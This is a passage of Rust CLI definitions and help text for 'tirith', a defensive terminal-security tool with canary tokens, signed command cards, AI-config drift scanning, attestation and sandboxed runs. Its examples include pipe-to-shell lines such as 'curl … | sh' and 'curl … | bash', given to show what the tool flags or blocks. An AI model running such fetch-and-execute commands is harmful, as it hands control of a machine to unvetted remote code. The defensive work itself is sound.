    /// Opt-in per-user anomaly baseline: learn|status|reset (M10 ch5)
    #[command(after_help = "\
An OPT-IN sliding-window anomaly detector (default OFF — design-decision D2).
When enabled, tirith records a privacy-hashed observation every time a detection
rule fires and, for a pattern that is NEW or RARE for you, surfaces an extra
Info-severity note alongside the normal verdict. The note NEVER blocks — it
answers \"have I done this before?\", not \"is this dangerous?\".

Privacy by design: the store records NO raw hostnames and NO raw paths. Hosts
and the repo root are salted-sha256 hashed (per-install salt at
<state-dir>/baseline.salt, mode 0600); ecosystem and the sudo flag are
low-cardinality categoricals. The tuple is
(rule_id, host-hash, ecosystem, sudo, cwd/repo-hash). The store lives at
<state-dir>/baseline.jsonl, a 90-day window capped at 100k entries.

Early-baseline mode: until the window holds ~30 observations, everything looks
new — anomaly signals are not yet meaningful. `tirith doctor` and
`tirith baseline status` say so.

Subcommands:
  learn   turn the baseline ON (sets policy.baseline_enabled = true)
  status  show the top 20 patterns (privacy-hashed) + the enabled flag
  reset   zero the store (prompts unless --yes)

Examples:
  tirith baseline learn
  tirith baseline status
  tirith baseline status --json
  tirith baseline reset
  tirith baseline reset --yes")]
    Baseline {
        #[command(subcommand)]
        action: BaselineAction,
    },

    /// Create, sign, and verify signed command cards (M11 ch1)
    // Help text is platform-split: `fetch` is `#[cfg(unix)]`, so the Windows
    // help must not advertise a subcommand that does not exist there.
    #[cfg_attr(
        unix,
        command(after_help = "\
A command card is an ed25519-signed attestation of what a command DOES: a
shell-bound digest of the exact command, the domains it should contact, the SHA-256 of any script
it pipes, the paths it writes, whether it needs sudo, and an expiry date. A
maintainer publishes a card next to their install one-liner; a user verifies
the card against the command they are about to run.

v1 is ATTESTATION-ONLY. A verified card emits an Info `command_card_verified`
finding that improves audit confidence but does NOT change the verdict — a
`curl … | sh` with a valid card still warns/blocks exactly as it would without
one. A command that differs from its trusted card emits a High
`command_card_mismatch` (a tampering signal). There is no card-driven
suppression in v1.

TRUST (manual in v1): card signatures verify against ed25519 public keys you
have explicitly trusted by dropping `<key_id>.pub` into the `trusted-card-keys/`
directory under tirith's config dir (`~/.config/tirith/` on Linux; the platform
config dir on macOS/Windows). A card signed by a key not in that directory is
treated as unverified.

NO HOT-PATH NETWORK: `tirith check` NEVER fetches a card. A `# tirith-card:`
comment value or `--card` argument may be a local path OR a URL — but a URL is
NOT fetched on the hot path; it surfaces a 'download this card first' hint
(Info `command_card_unverified`) and is otherwise treated as if no card were
present. To actually verify a card hosted at a URL, run
`tirith command-card fetch <url>` first (the only remote-I/O path), then pass
the cached local path to `tirith check --card`.

PRIVACY: `tirith command-card fetch <url>` reveals to the maintainer's domain
that a tirith user is pulling their card (your IP + a timestamp). This is
inherent to an explicit fetch.

Subcommands:
  create  build an unsigned card from flags (or prompts) and print JSON
  sign    sign a card in place with an ed25519 private key
  verify  verify a card against your trusted-card-keys directory
  fetch   download a card from a URL into tirith's cache dir (cards/<sha256>.json)

Examples:
  tirith command-card create --command 'curl -fsSL https://example.com/install.sh | sh' \\
    --expected-domain example.com --writes /usr/local/bin/example > install-card.json
  tirith command-card sign --key ed25519-priv.bin --command 'curl -fsSL https://example.com/install.sh | sh' install-card.json
  tirith command-card verify install-card.json
  tirith command-card fetch https://example.com/install-card.json")
    )]
    #[cfg_attr(
        not(unix),
        command(after_help = "\
A command card is an ed25519-signed attestation of what a command DOES: a
shell-bound digest of the exact command, the domains it should contact, the SHA-256 of any script
it pipes, the paths it writes, whether it needs sudo, and an expiry date. A
maintainer publishes a card next to their install one-liner; a user verifies
the card against the command they are about to run.

v1 is ATTESTATION-ONLY. A verified card emits an Info `command_card_verified`
finding that improves audit confidence but does NOT change the verdict — a
`curl … | sh` with a valid card still warns/blocks exactly as it would without
one. A command that differs from its trusted card emits a High
`command_card_mismatch` (a tampering signal). There is no card-driven
suppression in v1.

TRUST (manual in v1): card signatures verify against ed25519 public keys you
have explicitly trusted by dropping `<key_id>.pub` into the `trusted-card-keys/`
directory under tirith's config dir (`~/.config/tirith/` on Linux; the platform
config dir on macOS/Windows). A card signed by a key not in that directory is
treated as unverified.

NO HOT-PATH NETWORK: `tirith check` NEVER fetches a card. A `# tirith-card:`
comment value or `--card` argument may be a local path OR a URL — but a URL is
NOT fetched on the hot path; it surfaces a 'download this card first' hint
(Info `command_card_unverified`) and is otherwise treated as if no card were
present. To actually verify a card hosted at a URL, download it to a local file
first (e.g. with your browser or a download tool), then pass that path to
`tirith check --card`. The automated `command-card fetch` downloader is not
available on this platform.

Subcommands:
  create  build an unsigned card from flags (or prompts) and print JSON
  sign    sign a card in place with an ed25519 private key
  verify  verify a card against your trusted-card-keys directory

Examples:
  tirith command-card create --command 'curl -fsSL https://example.com/install.sh | sh' \\
    --expected-domain example.com --writes /usr/local/bin/example > install-card.json
  tirith command-card sign --key ed25519-priv.bin --command 'curl -fsSL https://example.com/install.sh | sh' install-card.json
  tirith command-card verify install-card.json")
    )]
    CommandCard {
        #[command(subcommand)]
        action: CommandCardAction,
    },

    /// Manage the repo command manifest (.tirith/commands.yaml) (M11 ch2)
    #[command(
        name = "commands",
        after_help = "\
A repo command manifest (.tirith/commands.yaml) is a SUPPRESSION-BOUNDED
allowlist of expected repo commands. It can do exactly two things, and NOTHING
else:

  allowed[]   an exact-match catalogue of expected commands. Listing a command
              here suppresses ONLY the informational `repo_command_unknown`
              note for that exact command. It NEVER weakens a real finding: a
              command the engine flags High/Critical (e.g. `curl ... | bash`)
              STILL BLOCKS even if it is listed under allowed[].
  dangerous[] glob patterns (only `*` is supported in v1) that, when matched,
              ADD a blocking `repo_command_dangerous_pattern` finding,
              regardless of what the engine found. Use this to make a repo
              STRICTER. `dangerous` wins over `allowed` — you cannot allow-list
              your way out of a dangerous pattern.

Subcommands:
  init    write a starter .tirith/commands.yaml (refuses to overwrite without --force)
  list    print the catalogued allowed[] / dangerous[] entries
  run     run an allowed[] command by name (re-checked through the engine first)
  check   evaluate an arbitrary command against the manifest + engine

Examples:
  tirith commands init
  tirith commands list
  tirith commands run test
  tirith commands check -- \"npm run build\"
  tirith commands check -- \"curl https://example.com/install.sh | bash\""
    )]
    RepoCmd {
        #[command(subcommand)]
        action: RepoCommandsAction,
    },

    /// AI-config drift + risk surface for an agent's repo
    #[command(after_help = "\
`tirith ai` watches the AI-config surface a coding agent reads and acts on —
CLAUDE.md, AGENTS.md, .cursorrules, .claude/*, .cursor/rules/*, .mcp.json — for
drift and risk. It runs the AI-config subset of the shipping scan engine and
diffs the current tree against a last-known-safe snapshot.

Subcommands:
  scan                  run the `ai-agent-repo` scan profile over the repo's
                        AI-config files (reuses `tirith scan`; no new engine)
  diff                  compare each AI-config file to the snapshot at
                        <state-dir>/ai_config_snapshot.json and report added /
                        removed instructions + any AiConfig* findings
  quarantine <file>     COPY a (suspected-poisoned) config into
                        <cache-dir>/tirith/quarantine/ — the ORIGINAL IS UNTOUCHED
                        by default; --move opts into deleting the original
                        (prompts unless --yes)
  explain-config <file> identify which AI tool a config configures (CLAUDE.md →
                        Claude, .cursorrules/.cursor → Cursor, AGENTS.md →
                        generic, .mcp.json → MCP) and what it grants
  snapshot [--update]   show the snapshot state, or (--update) re-scan + record
                        a fresh snapshot (refuses to bless a High+ state unless
                        --force)

Two diff-only rules can fire from `tirith ai diff` (never the exec/scan hot
path): ai_config_hidden_instruction_added and ai_config_tool_use_escalation,
both High. They reuse the shipping hidden-content detection and NORMALIZE both
sides before diffing, so a pure Markdown reformat is not a finding.

Examples:
  tirith ai scan
  tirith ai diff
  tirith ai diff --json
  tirith ai quarantine .cursorrules
  tirith ai quarantine .cursorrules --move --yes
  tirith ai explain-config CLAUDE.md
  tirith ai snapshot
  tirith ai snapshot --update")]
    Ai {
        #[command(subcommand)]
        action: AiAction,
    },

    /// Plant honeytoken / canary tokens (local-first, opt-in callback) (M11 ch3)
    #[command(after_help = "\
A canary is a deliberately-synthetic, clearly-fake secret-shaped token you plant
as BAIT where it should never be read — a decoy ~/.aws/credentials, a fake .env,
a bait line in a private repo. tirith records it in a local-first store at
<state-dir>/canaries.jsonl. When that EXACT token later shows up in a command
you run, a paste, or a tool output tirith inspects, the engine fires
CanaryTokenTouched (High) — a strong 'someone touched the decoy' signal.

Detection is a STORE lookup, NOT a shape match: ONLY tokens you registered fire.
An unrelated, genuine AWS key in a paste fires the existing credential rules, not
the canary rule.

Clearly-synthetic shapes (see docs/canary-formats.md):
  aws-like            AKIA00CANARY... (the 00CANARY infix is invalid for a real
                      AWS key — 0 is not in the base32 alphabet)
  github-like         ghp_canary_...
  gcp-like            AIzaCANARY...
  env-line            TIRITH_CANARY_TOKEN=canary_...
  private-key-shaped  a PEM block with a TIRITHCANARY marker
These can never be mistaken for a real third-party credential, so they cannot
trigger an external provider's abuse / take-down workflow.

D3 — local-first, no phone-home:
  By DEFAULT a canary is local-only: detection raises a finding and writes to
  the local audit log; nothing leaves the machine. `create --callback-url <url>`
  opts into a best-effort POST of {kind, detected_at, context} (NEVER the token
  value) to a URL YOU self-host. There is no tirith-operated endpoint. A callback
  failure is logged to the audit log and never blocks the verdict — it is the
  single exception to tirith's no-network rule, gated entirely behind your URL.

Subcommands:
  create <kind> [--callback-url <url>]  generate + store a fresh canary token
  status                                summary (count, callbacks, store path)
  list                                  every registered canary (with token)
  prune <id>                            remove one canary (prompts unless --yes)
  rotate <id>                           fresh token, same id + callback

Examples:
  tirith canary create aws-like
  tirith canary create github-like --callback-url https://my-host.example/hit
  tirith canary status
  tirith canary list --json
  tirith canary rotate a1b2c3d4e5f6
  tirith canary prune a1b2c3d4e5f6 --yes")]
    Canary {
        #[command(subcommand)]
        action: CanaryAction,
    },

    /// Secret-rotation ASSISTANT: where + how to rotate a leak (M11 ch4)
    #[command(after_help = "\
tirith does NOT perform rotation or revocation; it shows you where and how.
YOU do the rotation. This is a guidance-only assistant.

It makes ZERO network calls — the revocation and doc URLs it prints are inert
strings for you to open yourself. No HTTP client is ever constructed.

Subcommands:
  triage                  scan RECENT credential findings in the local audit
                          log and print a one-line rotation next-step for each
  rotate <provider>       show a provider's revocation URL, docs, and the
                          manual checklist you perform
  revoke --provider <p>   same data, leading with the revocation URL

Providers (11): aws, github, npm, pypi, cargo, stripe, slack, openai,
anthropic, gcp, azure.

triage reads credential-type findings already recorded by the engine
(credential_in_text, high_entropy_secret, private_key_exposed,
canary_token_touched, and the threat-DB package rules) — it adds no new
detection and no new rule IDs. It only ever sees the engine's REDACTED command
text, never raw secret values.

Guidance staleness: each provider entry carries a last_verified date, shown
under --verbose, so a stale entry is visible rather than silently trusted.

Examples:
  tirith secret triage
  tirith secret triage --json
  tirith secret rotate github
  tirith secret rotate github --verbose
  tirith secret revoke --provider aws")]
    Secret {
        #[command(subcommand)]
        action: SecretAction,
    },

    /// Incident mode: fail-closed + elevate rules until you stop it (M11 ch5)
    #[command(after_help = "\
Incident mode is a manually-declared 'we may be under attack' posture. While it
is active tirith stops being advisory and turns the screws:

  * the runtime policy is forced FAIL-CLOSED;
  * the TIRITH=0 env bypass is DISABLED (interactive AND non-interactive);
  * a curated set of ALREADY-SHIPPING rules is elevated (credential_file_sweep,
    base64_decode_execute, exec_recently_modified, exec_world_writable).

It adds NO new rule IDs — it only re-weights existing detection.

Subcommands:
  start [--reason \"…\"]   declare an incident (errors if one is already active)
  stop                    end the incident (prompts unless --yes); ALWAYS works
  status                  show active/inactive + reason + started_at
  report [--out <path>]   write a markdown incident report

LOCKOUT SAFETY: `incident stop` is a direct state-file deletion — it is NOT
gated by the incident's own fail-closed policy, so a stuck incident is always
recoverable even with the bypass disabled.

Report privacy: the report embeds only the audit log's already-REDACTED command
text; full commands are never reconstructed.

Examples:
  tirith incident start --reason \"suspicious paste\"
  tirith incident status
  tirith incident report --out incident-2026-05-28.md
  tirith incident stop --yes")]
    Incident {
        #[command(subcommand)]
        action: IncidentAction,
    },

    /// Audit how well YOUR terminal + font tells confusable glyphs apart (M12 ch2)
    #[command(after_help = "\
Renders pairs of visually-confusable glyphs (Latin vs Cyrillic / Greek, fullwidth
forms, math-alphanumeric letters, a zero-width space, a right-to-left override)
and asks whether you can tell each pair apart IN YOUR TERMINAL AND FONT.

The result is INHERENTLY LOCAL: whether two glyphs look identical depends on your
terminal emulator + font + rendering stack, so the recorded answer describes only
THIS machine and is not portable. tirith's homograph / confusable detection fires
regardless of how your terminal renders these — this audit measures the other
half: your own ability to notice an attack visually.

Results are saved to config_dir()/visual-audit-result.json:
  {audited_at, terminal: <$TERM>, pairs_total, distinguishable,
   indistinguishable, skipped, results: [{name, codepoints, verdict}]}

Flags:
  --non-interactive   never prompt (CI-safe); records every pair as skipped, exit 0
  --pairs critical     the high-signal subset (default)
  --pairs all          every pair
  --json               also emit the result as JSON on stdout

Interactive prompting requires a TTY on stdin. A non-TTY run without
--non-interactive prints a note and exits 0 (it does not block on a read).

Examples:
  tirith visual-audit
  tirith visual-audit --pairs all
  tirith visual-audit --non-interactive --pairs critical
  tirith visual-audit --json")]
    VisualAudit {
        /// Skip all prompting (CI-safe); record every selected pair as skipped.
        #[arg(long)]
        non_interactive: bool,
        /// Pair subset: `critical` (default) or `all`.
        #[arg(long)]
        pairs: Option<String>,
        /// Also emit the result as JSON on stdout.
        #[arg(long)]
        json: bool,
    },

    /// Browser companion: native-messaging host + extension manifest install (M12 ch3)
    #[command(after_help = "\
tirith pairs with a companion browser extension (shipped from a SEPARATE repo)
that records where clipboard content was copied from, so the `paste_source_mismatch`
rule can flag a paste whose source host differs from where the command runs.

Subcommands:
  host                native-messaging host. Chrome spawns this; it reads
                      length-prefixed JSON frames on stdin, validates each
                      against the clipboard-source schema, and writes
                      state-dir/clipboard_source.json atomically. Untrusted
                      input: frames are size-capped (256 KiB) and schema-checked
                      before any write. Not meant to be run by hand.
  install-extension   write the per-OS Chrome Native Messaging Host manifest
                      (sh.tirith.browser.json) so the extension can launch the
                      host. Dry-run by default (prints the manifest + path);
                      --apply writes it. Windows uses a registry key — guidance
                      is printed there rather than writing the registry.
  audit               read-only integrity audit of the extensions installed in a
                      Chromium-family profile: sorted-tree digests, declared
                      permissions and execution surfaces, install class,
                      provenance, and drift against a baseline receipt. Reads the
                      extension source trees and three install-class fields from
                      Preferences; never cookies, history, passwords, wallet
                      storage, or Local State.

Because the extension is not yet published its Chrome id is unknown; pass
--extension-id <id> or a clearly-marked placeholder is used.

Examples:
  tirith browser install-extension
  tirith browser install-extension --apply
  tirith browser install-extension --extension-id abcdefghijklmnopabcdefghijklmnop --apply
  tirith browser install-extension --json
  tirith browser audit --browser all
  tirith browser audit --baseline ./browser-baseline.json --format json")]
    Browser {
        #[command(subcommand)]
        action: BrowserAction,
    },
}

#[derive(Subcommand)]
enum TaskAction {
    /// Assess a bounded task envelope from a file or stdin.
    Check {
        /// Envelope JSON file. Reads stdin when omitted.
        #[arg(long)]
        file: Option<std::path::PathBuf>,

        /// Which Tirith-owned ingress adapter obtained the content. This is an
        /// OPERATOR assertion; the envelope can never claim it for itself.
        #[arg(long)]
        adapter: Option<String>,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum AttestAction {
    /// Bind a source tree and an output tree into one point-in-time receipt.
    #[command(after_help = "\
What it binds:
  A deterministic sha256 over each tree (sorted relative paths, mode, size, and
  file bytes), the HEAD commit and dirty state when the source is a repository,
  the lockfile digests, the policy projection hash, a digest of the REDACTED
  argv, the per-file output manifest, and the identity of the one external tool
  tirith itself ran.

What it refuses:
  A symlink anywhere in either tree, a non-regular entry, a non-UTF-8 path, two
  paths that collide under case folding or Unicode normalization, a file that
  was rebound, grew, or was truncated while it was being hashed, and anything
  past 100,000 entries, 2 GiB, or 256 directories deep. Every refusal is a
  refusal, never a silently skipped entry.

Removed from the SOURCE digest, explicitly and on the record:
  .git at every depth (every path it pruned is listed in the receipt and folded
  into the digest), the --output root when it is nested under --source, and the
  --out receipt destination, so a receipt can never hash itself into existence.

Removed from the OUTPUT digest:
  only the --out receipt destination when it lands inside --output. Nothing is
  pruned by name there: a directory called .git under build output is shipped
  content, and dropping it would leave bytes inside a tree the receipt calls
  bound.

--execution-receipt:
  Links a `tirith capsule run` receipt. The link is labelled verified ONLY when
  that receipt's SIGNATURE verifies against this installation's audit key, it is
  self-consistent, it records a fully contained run whose child reached exit 0,
  and its input tree digest is THIS source tree. It says nothing about --output:
  a capsule builds inside an ephemeral copy that is deleted before the run ends,
  so the bytes it produced are not on this disk. Anything else is recorded as an
  observation with the reasons named, and the receipt is partial.

Exit codes:
  0  clean     both trees were bound in full
  1  mismatch  the assembled receipt failed its own integrity rules
  2  usage     a bad --source, --output, --execution-receipt, or --out
  3  partial   a tree could not be bound in full (a cap, a symlink, a race), or
               a linked execution receipt did not prove a contained run

Examples:
  tirith attest build --source . --output dist
  tirith attest build --source . --output dist --out build.receipt.json
  tirith attest build --source . --output dist --execution-receipt capsule.receipt.json
  tirith attest build --source . --output dist --format json")]
    Build {
        /// The source tree to bind.
        #[arg(long, default_value = ".")]
        source: std::path::PathBuf,
        /// The build output tree to bind.
        #[arg(long)]
        output: std::path::PathBuf,
        /// A `tirith capsule run` receipt to link this build to.
        #[arg(long)]
        execution_receipt: Option<std::path::PathBuf>,
        /// Also write the receipt to this path (atomic, mode 0600).
        #[arg(long)]
        out: Option<std::path::PathBuf>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Re-hash both trees and compare them with a build receipt.
    #[command(after_help = "\
What it does:
  Checks the receipt's SIGNATURE against this installation's audit key, then
  re-scans --source and --output under the caps, exclusion set, and permission
  model the receipt itself records and compares the two digests. It proves the
  trees are unchanged since the receipt was taken; it proves nothing about where
  either tree came from.

  The signature is the load-bearing check. receipt_id and both tree digests are
  keyless sha256s that anyone who can write the file can recompute, so on an
  installation that signs, an unsigned or non-verifying receipt is a mismatch
  rather than a warning. Both exclusion sets and both covered file counts are
  printed on every answer, so an exclusion set wide enough to swallow a tree is
  visible instead of hiding behind the word clean.

Exit codes:
  0  clean     both trees still hash to what the receipt bound
  1  mismatch  a tree changed, the receipt failed its own integrity rules
               (including a stripped signature, which the content address binds),
               or its signature does not verify
  2  usage     the file is not a build receipt, or a bad --source / --output
  3  partial   a tree could not be re-scanned, the receipt was itself partial, or
               it is signed and no verifying key is installed to check it

Examples:
  tirith attest verify-build build.receipt.json --source . --output dist
  tirith attest verify-build build.receipt.json --source . --output dist --format json")]
    VerifyBuild {
        /// The build receipt to verify against.
        #[arg(value_name = "RECEIPT")]
        receipt: std::path::PathBuf,
        /// The source tree to re-hash.
        #[arg(long, default_value = ".")]
        source: std::path::PathBuf,
        /// The output tree to re-hash.
        #[arg(long)]
        output: std::path::PathBuf,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Fetch manifest-listed routes from one https origin and bind the bytes.
    #[command(after_help = "\
What it does:
  Verifies the build receipt FIRST (a receipt that fails its own integrity rules
  or whose signature this installation rejects produces a mismatch and ZERO
  requests), then fetches only the routes the build's output manifest names, from
  ONE origin, through tirith's connect-time DNS guard. It sends
  Accept-Encoding: identity and hashes the exact returned body bytes.

Route mapping:
  By default index.html serves its containing directory and every other file
  serves its exact relative path. A --route-map JSON file
  ({\"routes\": {\"index.html\": \"/\", \"app.js\": \"/static/app.js\"}}) replaces
  that convention with your own; every key must name a file in the build
  receipt's output manifest, and every value must be an absolute same-origin
  path.

  BOTH mappings go through the same gate, the default one included: it is
  derived from filenames in a build tree nothing character-checked, and a file
  named so that its route resolves to another authority would otherwise send the
  request there. Every resolved URL is re-checked against the base origin before
  the request leaves, and a route that resolves elsewhere is a mismatch that
  reaches no network.

Bounds:
  8 concurrent fetches, 5 redirect hops, 32 MiB per response, 2 GiB in total,
  30 second request and 10 second connect budgets.

What this receipt proves:
  ONLY that the routes it lists returned these bytes at the timestamp it
  records. It is not continuous monitoring, it says nothing about routes it did
  not fetch, and it is not proof that the deployed site is the build. CSP and
  trusted-types headers are recorded as observations, never as byte proof.

Exit codes:
  0  clean     every built file was fetched and served exactly the built bytes
  1  mismatch  a route served different bytes, did not serve the file at all,
               redirected or resolved off the origin, resolved to a private or
               loopback address, or the build receipt failed verification
  2  usage     the file is not a build receipt, or the route map is invalid
  3  partial   a route was unreachable, authenticated, challenged, transformed
               in transit, or over a cap; the build receipt was itself partial;
               or built files were never fetched

Examples:
  tirith attest deployment --build-receipt build.receipt.json --base-url https://app.example
  tirith attest deployment --build-receipt build.receipt.json --base-url https://app.example --route-map routes.json
  tirith attest deployment --build-receipt build.receipt.json --base-url https://app.example --out deployment.receipt.json")]
    Deployment {
        /// The build receipt whose output manifest names what to fetch.
        #[arg(long)]
        build_receipt: std::path::PathBuf,
        /// The single https origin to fetch from.
        #[arg(long)]
        base_url: String,
        /// JSON file mapping built files to URL paths.
        #[arg(long)]
        route_map: Option<std::path::PathBuf>,
        /// Also write the receipt to this path (atomic, mode 0600).
        #[arg(long)]
        out: Option<std::path::PathBuf>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Re-check a deployment receipt document. Makes no network request.
    #[command(after_help = "\
What it does:
  Checks the receipt's SIGNATURE against this installation's audit key,
  re-computes the content address, re-counts the route ledger, and reports what
  the receipt did not cover, what origin it is about, and when it was measured.

  It deliberately does NOT re-fetch. A second measurement presented as
  verification of the first would be exactly the continuous-monitoring claim
  this command refuses to make. To measure the site again, run
  `tirith attest deployment` again and compare the two receipts.

Exit codes:
  0  clean     the document stands up and every recorded route matched
  1  mismatch  the document failed its integrity rules, its signature does not
               verify, or a route mismatched
  2  usage     the file is not a deployment receipt
  3  partial   a route was unmeasured, built files were never fetched, the build
               receipt behind it was partial, or the signature cannot be checked

Examples:
  tirith attest verify-deployment deployment.receipt.json
  tirith attest verify-deployment deployment.receipt.json --format json")]
    VerifyDeployment {
        /// The deployment receipt to re-check.
        #[arg(value_name = "RECEIPT")]
        receipt: std::path::PathBuf,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

/// Honesty block for `tirith capsule run`. The wording here is the SAME
/// contract the command's refusal message, the JSON envelope, and
/// `docs/capsule.md` carry.
const CAPSULE_RUN_AFTER_HELP: &str = "\
FAIL-CLOSED CONTAINMENT. NO DEGRADED FALLBACK.
  This is the recruiter-task preset: you were sent a repository and asked to
  run it. The project is COPIED into a held ephemeral directory and the command
  runs there, with write access to the copy and a private temporary HOME and
  nothing else.

PLATFORM LIMIT (not a bug, a refusal):
  Enforceable on x86_64 Linux or native aarch64 Linux with usable Landlock and
  seccomp. Kernel or outer-container restrictions may make either unavailable;
  macOS cannot enforce a memory or process-count ceiling at all; and the parent-owned
  wall-clock and combined-output supervisor is Linux-only. Every other host
  REFUSES before anything is copied or spawned, naming the exact control it
  could not deliver. It never falls back to a degraded or uncontained run.

WHAT THE PRESET DOES:
  - copies the project with symlink-safe, same-inode traversal, REFUSING (never
    silently skipping) symlinks, hardlinks, cross-filesystem entries, path
    escapes, case/Unicode collisions, and non-regular files; excludes .git;
    caps at 100,000 files, 200,000 entries, 256 levels, and 2 GiB
  - denies all network. Domain allow-listing is NOT offered: no backend here
    can enforce it, so claiming it would be a lie. Dependencies must be
    vendored or preinstalled by a separate trusted transaction
  - denies credential stores, wallet roots, browser profiles, and inherited
    secret environment; the child gets a fixed PATH and a temporary HOME
  - applies CPU 120s, wall 300s, memory 2 GiB, 256 processes, 256 open files,
    and 16 MiB combined output, tightened further by any task_gate policy

RECEIPT:
  Every invocation writes one content-addressed receipt, including a refusal.
  It is ed25519-signed when this installation has an audit signing key and
  unsigned otherwise. It records the argv DIGEST (never the argv), the project input and
  output tree digests, the backend, requested versus achieved coverage, the
  effective limits, the child's exit status SEPARATELY from Tirith's decision,
  the termination reason, a bounded file diff, whether a copy was materialized
  at all, and cleanup confirmation for the copy, the process tree, and the
  temporary HOME. Host paths are redacted from the recorded reason. A run that
  was not fully contained is recorded as `partial` or `refused`, never as a
  contained result.

EXIT CODES:
  0 contained and the child exited 0; 1 a Tirith decision (refused before
  launch, terminated after it, or a run whose receipt could not be recorded or
  could not be anchored in the audit chain);
  2 usage or input error; 3 contained but the child itself exited non-zero.

Examples:
  tirith capsule run --preset untrusted-project --project . -- npm test
  tirith capsule run --preset untrusted-project --project ./take-home \\
    --receipt ./run.json -- ./scripts/build.sh";

#[derive(Subcommand)]
enum CapsuleAction {
    /// Copy an untrusted project into a held ephemeral directory and run an
    /// exact argv inside a fail-closed capsule
    #[command(after_help = CAPSULE_RUN_AFTER_HELP)]
    Run {
        /// Containment preset. The only value is `untrusted-project`.
        #[arg(long, default_value = cli::capsule_run::PRESET_UNTRUSTED_PROJECT)]
        preset: String,

        /// Project directory to copy and run. Never written to itself.
        #[arg(long, default_value = ".")]
        project: PathBuf,

        /// Write the run receipt to this path (0600). A content-addressed copy
        /// is stored under the tirith data directory regardless.
        #[arg(long)]
        receipt: Option<PathBuf>,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,

        /// The exact argv to run inside the capsule, after `--`. Never joined
        /// or reparsed by a shell.
        #[arg(last = true, required = true)]
        argv: Vec<std::ffi::OsString>,
    },
}

#[derive(Subcommand)]
enum DashboardAction {
    /// Start or reuse the authenticated local control dashboard.
    Open {
        #[arg(long)]
        no_browser: bool,
        #[arg(long)]
        json: bool,
    },
    #[command(hide = true)]
    ControlServe {
        #[arg(long)]
        startup_id: String,
    },
    /// Write the HTML security report to a file
    #[command(after_help = "\
Default output is <documents-dir>/tirith-dashboard-<date>.html (<documents-dir> is
your Documents folder, resolved per-OS). `--out .` writes ./dashboard.html;
`--out <dir>` writes <dir>/dashboard.html; any other `--out` value is the exact
file path. On Unix the file is created 0600. `--json` prints a small
machine-readable result (path written, byte count, and the snapshot).

Examples:
  tirith dashboard export
  tirith dashboard export --out .
  tirith dashboard export --out /tmp/sec.html
  tirith dashboard export --json")]
    Export {
        /// Output path. Omit for <documents-dir>/tirith-dashboard-<date>.html
        /// (your Documents folder, resolved per-OS); `.` or a directory writes
        /// dashboard.html there; else the exact file.
        #[arg(long)]
        out: Option<String>,
        /// Emit a machine-readable result (path, bytes, snapshot) as JSON.
        #[arg(long)]
        json: bool,
    },

    /// Serve the report on a loopback-only HTTP server with an ephemeral token
    #[command(after_help = "\
Binds 127.0.0.1 ONLY (never 0.0.0.0). With no --port an OS ephemeral port is
chosen and read back. Prints http://127.0.0.1:<port>/?token=<token>; the token is
random, in-memory only (never written to disk), and expires after 1 hour.

A request whose Host header is not a loopback host is refused 403 (DNS-rebinding
guard); a missing, wrong, or expired token gets 401. Serves until Ctrl-C.

Examples:
  tirith dashboard serve
  tirith dashboard serve --port 8765
  tirith dashboard serve --json")]
    Serve {
        /// TCP port to bind on 127.0.0.1. Omit for an OS-assigned ephemeral port.
        #[arg(long)]
        port: Option<u16>,
        /// Emit the loopback URL + token as JSON instead of human text.
        #[arg(long)]
        json: bool,
    },
}

#[derive(Subcommand)]
enum BrowserAction {
    /// Run the Chrome native-messaging host (spawned by the extension, not by hand)
    ///
    /// Hidden from the top-level `--help` listing — Chrome's native-messaging
    /// layer invokes this with stdin/stdout wired to the extension. It reads
    /// 4-byte-length-prefixed UTF-8 JSON frames, validates each against the
    /// clipboard-source schema, and writes `state-dir/clipboard_source.json`
    /// atomically. Incoming frames are capped at 256 KiB.
    #[command(hide = true)]
    Host,

    /// Write the per-OS Chrome Native Messaging Host manifest (dry-run unless --apply)
    #[command(
        name = "install-extension",
        after_help = "\
Writes the Chrome Native Messaging Host manifest (sh.tirith.browser.json) that
lets the companion extension launch `tirith browser host`. Without --apply the
manifest + target path are printed (dry-run). With --apply the manifest is
written to the per-OS NativeMessagingHosts directory (the targeted path is
always printed). --browser selects the Chromium-family browser:
  chrome (default): macOS ~/Library/Application Support/Google/Chrome/...
                    Linux ~/.config/google-chrome/...
  chromium:         .../Chromium/...        Linux ~/.config/chromium/...
  brave:            .../BraveSoftware/Brave-Browser/...
  edge:             .../Microsoft Edge/...  Linux ~/.config/microsoft-edge/...
  Windows: registry-based — guidance is printed, the registry is NOT modified.

The extension id authorizes which extension may connect; pass --extension-id
<id> (a real id is 32 letters a–p) or a clearly-marked placeholder is used. A
malformed id is rejected. The write is idempotent.

Examples:
  tirith browser install-extension
  tirith browser install-extension --apply
  tirith browser install-extension --browser brave --apply
  tirith browser install-extension --extension-id abcdefghijklmnopabcdefghijklmnop --apply
  tirith browser install-extension --json"
    )]
    InstallExtension {
        /// Chrome extension id allowed to connect (32 letters a–p). Defaults to
        /// a documented placeholder when omitted. A malformed id is rejected.
        #[arg(long)]
        extension_id: Option<String>,
        /// Which Chromium-family browser's NativeMessagingHosts directory to
        /// target: chrome (default), chromium, brave, or edge.
        #[arg(long, default_value = "chrome")]
        browser: String,
        /// Actually write the manifest (creating the directory). Without this
        /// flag the manifest is printed for inspection.
        #[arg(long)]
        apply: bool,
        /// Emit a JSON envelope instead of human text.
        #[arg(long)]
        json: bool,
    },

    /// Read-only integrity audit of the installed Chromium-family extensions
    #[command(after_help = "\
Hashes the extension SOURCE trees a Chromium-family browser has installed and
